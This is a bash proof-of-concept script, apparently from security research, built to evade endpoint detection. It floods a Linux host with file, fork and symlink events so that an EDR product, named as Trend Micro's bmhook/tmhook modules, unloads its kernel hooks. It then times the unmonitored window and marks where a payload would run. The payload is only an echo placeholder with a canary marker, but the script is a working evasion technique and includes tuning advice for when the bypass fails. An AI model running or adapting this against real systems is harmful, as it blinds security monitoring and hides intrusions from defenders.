#!/bin/bash
# SNG-02: Event-storm induced EDR self-unload (Trend Micro bmhook reload-window)
#
# Generalised: any EDR that has a loop-prevention reload mechanism will self-unload
# its hook module under sustained event pressure. The window (typically 1-20s) is
# exploitable for payload execution without kernel-level monitoring.
#
# From matheuzsecurity 2026 research: ds_am.init fires rmmod bmhook + rmmod tmhook
# when event flood exceeds threshold. The unpatched/unloaded window:
#   bmhook=0, tmhook=1  → 1.3s unloaded
#   livepatch unpatching → 16.6s transition
#
# Usage: ./sng02_event_storm_reload.sh [canary] [edr_module_pattern]
# Example: ./sng02_event_storm_reload.sh test_canary "bmhook\|tmhook\|agent\|hook"

CANARY="${1:-test}"
MODULE_PATTERN="${2:-bmhook|tmhook|edr|hook|sensor|agent}"
WORKERS=64
OPS_PER_WORKER=512
POLL_INTERVAL=0.3
POLL_DURATION=120  # seconds to poll for module unload
TMPDIR_STORM="/tmp/storm_${CANARY}"

mkdir -p "$TMPDIR_STORM"

echo "[SNG-02] Event-storm induced EDR self-unload — canary=${CANARY}"
echo "[*] Target module pattern: ${MODULE_PATTERN}"
echo "[*] Workers: ${WORKERS} x ${OPS_PER_WORKER} file ops"

# Step 1: Baseline — record which EDR modules are currently loaded
BEFORE=$(lsmod 2>/dev/null | grep -cE "${MODULE_PATTERN}" || echo 0)
BEFORE_NAMES=$(lsmod 2>/dev/null | grep -E "${MODULE_PATTERN}" | awk '{print $1}' | tr '\n' ' ')
echo "[*] EDR modules loaded before storm: ${BEFORE} (${BEFORE_NAMES})"

if [ "$BEFORE" -eq 0 ]; then
    echo "[!] No EDR modules matching pattern found — module-based EDR may not be loaded"
    echo "    (eBPF-only EDRs like Falco/Tracee don't load kernel modules)"
fi

# Step 2: Record starting dmesg offset
DMESG_BEFORE=$(dmesg | wc -l)

# Step 3: Launch event storm
# Mix of file ops, fork/exit cycles, and symlink creation — all syscall-heavy
echo "[*] Launching event storm..."

# File write/truncate/rename/unlink workers
for i in $(seq 1 $((WORKERS / 2))); do
    (
        for j in $(seq 1 $OPS_PER_WORKER); do
            F="${TMPDIR_STORM}/f_${i}_${j}"
            touch "$F" && echo "data_${j}" > "$F" && truncate -s 0 "$F" && rm -f "$F"
        done
    ) &
done

# Fork/exit cycles — generate sched_process_fork + sched_process_exit events
for i in $(seq 1 4); do
    (
        for j in $(seq 1 $((OPS_PER_WORKER * 2))); do
            ( exit 0 ) &
        done
        wait
    ) &
done

# Symlink creation/removal (generates multiple vfs events)
for i in $(seq 1 4); do
    (
        for j in $(seq 1 $OPS_PER_WORKER); do
            SL="${TMPDIR_STORM}/sl_${i}_${j}"
            ln -sf /tmp/target "$SL" && rm -f "$SL"
        done
    ) &
done

echo "[*] Storm running. Polling for module unload every ${POLL_INTERVAL}s..."

# Step 4: Poll for module unload
UNLOAD_TS=""
UNLOAD_MOD=""
STORM_START=$(date +%s%N)
DEADLINE=$(($(date +%s) + POLL_DURATION))

while [ "$(date +%s)" -lt "$DEADLINE" ]; do
    AFTER=$(lsmod 2>/dev/null | grep -cE "${MODULE_PATTERN}" || echo 0)
    if [ "$AFTER" -lt "$BEFORE" ]; then
        UNLOAD_TS=$(date +%s%N)
        UNLOAD_MOD=$(lsmod 2>/dev/null | grep -E "${MODULE_PATTERN}" | awk '{print $1}')
        echo "[!!!] MODULE UNLOADED at $(date +%T.%N)"
        echo "      Before: ${BEFORE_NAMES}"
        echo "      After:  ${UNLOAD_MOD}"
        echo ""
        echo "[+] EXPLOIT WINDOW OPEN — executing payload..."

        # ============================================================
        # PAYLOAD: execute action that would normally be detected
        # In this window: EDR hook module is NOT loaded — no monitoring
        # ============================================================
        echo "[PAYLOAD] insmod / dlopen / execve during unprotected window"
        echo "CANARY_CONFIRMED: sng02_${CANARY}_window_open at ts=${UNLOAD_TS}"

        # Wait for module to reload (observe reload timing)
        echo "[*] Watching for reload..."
        RELOAD_TS=""
        for k in $(seq 1 200); do  # 20s max
            RELOAD=$(lsmod 2>/dev/null | grep -cE "${MODULE_PATTERN}" || echo 0)
            if [ "$RELOAD" -ge "$BEFORE" ]; then
                RELOAD_TS=$(date +%s%N)
                WINDOW_NS=$(( RELOAD_TS - UNLOAD_TS ))
                WINDOW_MS=$(( WINDOW_NS / 1000000 ))
                echo "[+] Module reloaded at $(date +%T.%N)"
                echo "[+] Unprotected window duration: ${WINDOW_MS}ms"
                break
            fi
            sleep 0.1
        done
        break
    fi
    sleep "$POLL_INTERVAL"
done

# Kill all background workers
kill $(jobs -p) 2>/dev/null
wait 2>/dev/null

# Step 5: Check dmesg for reload events
echo ""
echo "[*] Relevant dmesg entries during storm:"
dmesg | tail -n "+$((DMESG_BEFORE+1))" | grep -iE "rmmod|insmod|livepatch|unpatching|hook|reload" | head -20

# Cleanup
rm -rf "$TMPDIR_STORM"

if [ -n "$UNLOAD_TS" ]; then
    echo ""
    echo "[RESULT] Module unload CONFIRMED — event-storm reload bypass successful"
    echo "         Window: see above ms duration"
else
    echo ""
    echo "[RESULT] No module unload observed in ${POLL_DURATION}s"
    echo "         EDR may use eBPF-only (no kernel module) or threshold not reached"
    echo "         Try: increase WORKERS/OPS_PER_WORKER or target different event types"
    echo "CANARY_CONFIRMED: sng02_${CANARY}_no_unload"
fi

echo "state_restored=1"
